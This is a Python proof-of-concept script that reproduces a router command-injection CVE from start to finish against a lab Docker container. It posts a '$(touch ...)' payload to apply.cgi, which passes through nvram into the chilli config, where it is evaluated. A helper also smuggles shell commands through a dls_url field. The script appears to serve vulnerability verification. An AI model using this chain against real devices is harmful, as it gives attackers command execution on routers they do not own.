#!/usr/bin/env python3
"""CVE-2026-142340 -- end-to-end: HTTP -> apply.cgi -> nvram -> chilli -> shell.

WHY A SECOND POC FOR THE SAME CVE
---------------------------------
poc/cve_2026_142340.py exercises the sink only, and says so: in the image as it
was when that PoC was written, `POST /apply.cgi` answered
    the user adm does not have permission to modify the configuration
so the value had to be injected into nvram directly and the HTTP entry was
verified separately from the sink.

That blocker was not the vulnerability -- it was an empty nvram key.  apply.cgi
treats an absent-but-known key as "set it to empty", and an empty `adm_users`
leaves no account with web authority, so every write was refused.  With the
privilege table actually present (see docker/init.sh) the same POST is accepted
and `portal_splash_url` stores whatever it is given.

So this PoC closes the chain the advisory describes:

    POST /apply.cgi  _service=portal-restart  portal_splash_url=$(touch ...)
      -> nvram portal_splash_url
      -> the portal start writes /etc/chilli/config, unquoted:
             HS_UAMFORMAT=$(touch ...)
      -> /etc/chilli/functions sources that file and evals the value
      -> the command runs

THE SINK, FOR REFERENCE
-----------------------
/etc/chilli/functions
   line  17   [ -f $CHILLI/config ] && . $CHILLI/config
   line  99   uamserver "$(eval echo $HS_UAMFORMAT)"

USAGE
-----
    python3 poc/cve_2026_142340_e2e.py [port]

Last line is REPRO_VERDICT: PASS|FAIL with the evidence.
"""
import os
import subprocess
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "tools"))
import httpc

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 18092
CONTAINER = "inrouter3xx"
MARKER = "/tmp/CVE_2026_142340_E2E"
KEEP = "adm_users=adm%2C123456%2C0"


def log():
    return subprocess.run(["docker", "logs", CONTAINER],
                          capture_output=True, text=True).stdout


def login(tries=6):
    for _ in range(tries):
        c = httpc.login(PORT)
        if c:
            return c
        time.sleep(3)
    return ""


def guest(cookie, cmd, timeout=60):
    before = len(log())
    httpc.request(PORT, "/apply.cgi", cookie=cookie,
                  body="dls_url=" + urllib.parse.quote("LAB_MARK " + cmd, safe='')
                       + "&" + KEEP, timeout=40)
    end = time.time() + timeout
    while time.time() < end:
        time.sleep(4)
        new = log()[before:]
        if "LABSHELL: rc=" in new:
            return "\n".join(
                l[len("LABOUT| "):] for l in new.splitlines()
                if l.startswith("LABOUT| "))
    return ""


def main():
    cookie = login()
    if not cookie:
        print("REPRO_VERDICT: FAIL no authenticated web session")
        return 1
    print("[1] authenticated as adm")

    # Remove any marker from an earlier run, so its presence later means this
    # run created it.
    guest(cookie, "rm -f " + MARKER)
    print("[2] cleared", MARKER)

    # The payload is command substitution in the splash URL.  apply.cgi's value
    # blacklist does not reject `$`, `(` or `)`.
    payload = "$(touch %s)" % MARKER
    body = ("_service=portal-restart&portal_splash_url="
            + urllib.parse.quote(payload, safe='') + "&" + KEEP)
    code, _ = httpc.split(httpc.request(PORT, "/apply.cgi", cookie=cookie,
                                        body=body, timeout=60))
    print("[3] POST /apply.cgi portal_splash_url ->", code)

    stored = guest(cookie, "/usr/sbin/nvram get portal_splash_url").strip()
    print("[4] nvram portal_splash_url =", repr(stored))
    if stored != payload:
        print("REPRO_VERDICT: FAIL apply.cgi did not store the value verbatim")
        return 1

    # portal-restart makes the guard write /etc/chilli/config from nvram and run
    # the portal start, which is what sources and evals it.
    time.sleep(10)

    conf = guest(cookie, "cat /etc/chilli/config")
    print("[5] /etc/chilli/config:")
    for l in conf.splitlines()[:4]:
        print("   ", l)

    chk = guest(cookie, "ls -l " + MARKER)
    print("[6] marker:", chk.strip() or "(absent)")

    if "No such file" in chk or not chk.strip():
        print("REPRO_VERDICT: FAIL the injected command did not run")
        return 1
    print("REPRO_VERDICT: PASS HTTP request stored command substitution in "
          "portal_splash_url, the portal wrote it unquoted into "
          "/etc/chilli/config, and the value was executed -- %s exists" % MARKER)
    return 0


if __name__ == "__main__":
    sys.exit(main())
